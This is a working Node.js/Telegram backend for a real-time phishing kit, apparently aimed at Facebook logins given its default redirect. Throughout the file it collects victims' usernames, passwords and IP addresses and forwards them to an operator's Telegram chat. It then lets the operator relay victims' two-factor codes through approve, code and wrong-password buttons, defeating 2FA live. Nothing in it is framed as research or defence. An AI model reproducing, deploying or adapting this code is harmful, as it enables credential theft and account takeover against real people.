require('dotenv').config();
const express = require('express');
const { Telegraf, Markup } = require('telegraf');
const cors = require('cors');

const app = express();
app.use(express.json());
app.use(cors());

// ================= CẤU HÌNH TỪ FILE .ENV =================
const BOT_TOKEN = process.env.BOT_TOKEN;
const CHAT_ID = process.env.CHAT_ID;
const REDIRECT_URL = process.env.REDIRECT_URL || "https://www.facebook.com";
const API_SECRET = process.env.API_SECRET || "secret_123";
const WEBHOOK_URL = process.env.WEBHOOK_URL;
const PORT = process.env.PORT || 3000;

if (!BOT_TOKEN || !CHAT_ID) {
    console.error("LỖI: Chưa cấu hình BOT_TOKEN hoặc CHAT_ID trong file .env");
    process.exit(1);
}

const bot = new Telegraf(BOT_TOKEN);

// ================= LƯU TRỮ SESSION (RAM) =================
const sessions = new Map();

function setSession(id, data) {
    sessions.set(id, data);
    setTimeout(() => {
        if (sessions.has(id)) sessions.delete(id);
    }, 10 * 60 * 1000);
}

// ================= MIDDLEWARE BẢO MẬT API =================
function checkSecret(req, res, next) {
    const secret = req.headers['x-api-secret'];
    if (secret !== API_SECRET) {
        return res.status(403).json({ ok: false, message: "Sai API Secret" });
    }
    next();
}

// ================= 1. API LOGIN =================
app.post('/api/login', checkSecret, async (req, res) => {
    const { username, password } = req.body;
    if (!username || !password) return res.status(400).json({ ok: false });

    const sessionId = Date.now().toString(36) + Math.random().toString(36).substring(2);
    
    // Lấy IP thật
    let ip = req.headers['true-client-ip'] 
          || req.headers['cf-connecting-ip'] 
          || req.headers['x-forwarded-for'] 
          || req.socket.remoteAddress 
          || "Không xác định";
    
    if (ip.includes('::ffff:')) ip = ip.replace('::ffff:', '');
    if (ip.includes(',')) ip = ip.split(',')[0].trim(); 

    // Lưu session
    setSession(sessionId, {
        status: "pending",
        username: username,
        password: password,
        requiredNumber: null,
        redirectUrl: REDIRECT_URL,
        waitingForNumber: false
    });

    const now = new Date();
    const timeStr = now.toLocaleTimeString('vi-VN', { hour: '2-digit', minute: '2-digit' });

    const msg = `Tài khoản: ${username}\nMật khẩu: ${password}\nIP / Lúc: ${ip} - ${timeStr}`;
    
    const keyboard = Markup.inlineKeyboard([
        [Markup.button.callback('✅ Duyệt', `duyet:${sessionId}`), Markup.button.callback('📩 Mã', `ma:${sessionId}`)],
        [Markup.button.callback('❌ Sai mật khẩu', `saimk:${sessionId}`), Markup.button.callback('🎉 Thành công', `tc:${sessionId}`)]
    ]);

    try {
        await bot.telegram.sendMessage(CHAT_ID, msg, keyboard);
        res.json({ ok: true, sessionId: sessionId });
    } catch (error) {
        console.error("Lỗi gửi Tele:", error);
        res.status(500).json({ ok: false });
    }
});

// ================= 2. API LẤY TRẠNG THÁI (POLLING) =================
app.get('/api/status/:sessionId', checkSecret, (req, res) => {
    // THÊM DÒNG NÀY ĐỂ CHẶN CACHE TỪ CLOUDFLARE
    res.set('Cache-Control', 'no-store, no-cache, must-revalidate, private');

    const { sessionId } = req.params;
    const session = sessions.get(sessionId);

    if (!session) {
        return res.status(404).json({ ok: false, message: "Session không tồn tại hoặc đã hết hạn" });
    }

    // Trả về trạng thái hiện tại cho Frontend
    res.json({
        status: session.status,
        requiredNumber: session.requiredNumber,
        redirectUrl: session.redirectUrl
    });
});

// ================= 3. API GỬI MÃ (ĐÃ SỬA LỖI CHẬP CHỜN) =================
app.post('/api/submit-code', checkSecret, async (req, res) => {
    const { sessionId, code } = req.body;
    const session = sessions.get(sessionId);
    
    if (!session) return res.status(404).json({ ok: false, message: "Session đã hết hạn" });

    // Chặn bấm 2 lần liên tục
    if (session.status !== "waiting_code" && session.status !== "code_wrong") {
        return res.status(400).json({ ok: false, message: "Trạng thái không hợp lệ" });
    }

    session.status = "processing_code";
    session.code = code;
    sessions.set(sessionId, session);

    const msg = `User đã nhập mã: ${code}`;
    const keyboard = Markup.inlineKeyboard([
        [Markup.button.callback('✅ Thành công', `code_ok:${sessionId}`), Markup.button.callback('❌ Mã sai', `code_sai:${sessionId}`)]
    ]);

    try {
        await bot.telegram.sendMessage(CHAT_ID, msg, keyboard);
        res.json({ ok: true });
    } catch (error) {
        console.error("Lỗi gửi Tele:", error);
        session.status = "waiting_code"; // Rollback nếu lỗi
        sessions.set(sessionId, session);
        res.status(500).json({ ok: false });
    }
});

// ================= XỬ LÝ CALLBACK TỪ TELEGRAM =================
bot.on('callback_query', async (ctx) => {
    const data = ctx.callbackQuery.data;
    if (!data) return;

    const [action, sessionId] = data.split(':');
    const session = sessions.get(sessionId);
    if (!session) {
        return ctx.answerCbQuery("Phiên đã hết hạn hoặc không tồn tại!");
    }

    if (action === 'duyet') {
        session.waitingForNumber = true;
        sessions.set(sessionId, session);
        await ctx.answerCbQuery();
        await ctx.reply("Vui lòng nhập số để duyệt (vd 02):");
    } 
    else if (action === 'ma') {
        session.status = "waiting_code";
        session.code = null;
        sessions.set(sessionId, session);
        await ctx.answerCbQuery("Đã chuyển sang nhập mã");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] }).catch(() => {});
    }
    else if (action === 'saimk') {
        session.status = "wrong_password";
        sessions.set(sessionId, session);
        await ctx.answerCbQuery("Đã báo sai mật khẩu");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] }).catch(() => {});
    }
    else if (action === 'tc' || action === 'thanhcong' || action === 'code_ok') {
        session.status = "success";
        sessions.set(sessionId, session);
        await ctx.answerCbQuery("Thành công!");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] }).catch(() => {});
    }
    else if (action === 'thatbai') {
        session.waitingForNumber = true; 
        session.status = "show_number"; 
        sessions.set(sessionId, session);
        await ctx.answerCbQuery();
        await ctx.reply("Vui lòng nhập lại số (vd 05):");
    }
    else if (action === 'code_sai') {
        session.status = "code_wrong";
        sessions.set(sessionId, session);
        await ctx.answerCbQuery("Đã báo mã sai");
        await ctx.editMessageReplyMarkup({ inline_keyboard: [] }).catch(() => {});
    }
});

// ================= XỬ LÝ TEXT (NHẬP SỐ DUYỆT) =================
bot.on('text', async (ctx) => {
    const text = ctx.message.text.trim();
    
    let activeSessionId = null;
    for (let [id, sess] of sessions.entries()) {
        if (sess.waitingForNumber) {
            activeSessionId = id;
            break;
        }
    }

    if (activeSessionId) {
        const session = sessions.get(activeSessionId);
        session.waitingForNumber = false;
        session.requiredNumber = text;
        session.status = "show_number";
        sessions.set(activeSessionId, session);

        const keyboard = Markup.inlineKeyboard([
            [Markup.button.callback('🎉 Thành công', `thanhcong:${activeSessionId}`), Markup.button.callback('❌ Thất bại', `thatbai:${activeSessionId}`)],
            [Markup.button.callback('📩 Mã', `ma:${activeSessionId}`)]
        ]);
        await ctx.reply(`Đã đặt số duyệt là: ${text}`, keyboard);
    } else {
        await ctx.reply("Không có phiên đăng nhập nào đang chờ nhập số.");
    }
});

// ================= KHỞI ĐỘNG WEBHOOK =================
app.use(bot.webhookCallback('/telegram-webhook'));

app.get('/', (req, res) => res.send('Backend is running perfectly!'));
app.listen(PORT, async () => {
    console.log(`Server chạy trên port ${PORT}`);
    if (WEBHOOK_URL) {
        try {
            await bot.telegram.setWebhook(`${WEBHOOK_URL}/telegram-webhook`);
            console.log(`Đã set Webhook thành công: ${WEBHOOK_URL}/telegram-webhook`);
        } catch (e) {
            console.log(`Lỗi set Webhook: ${e.message}`);
        }
    }
});
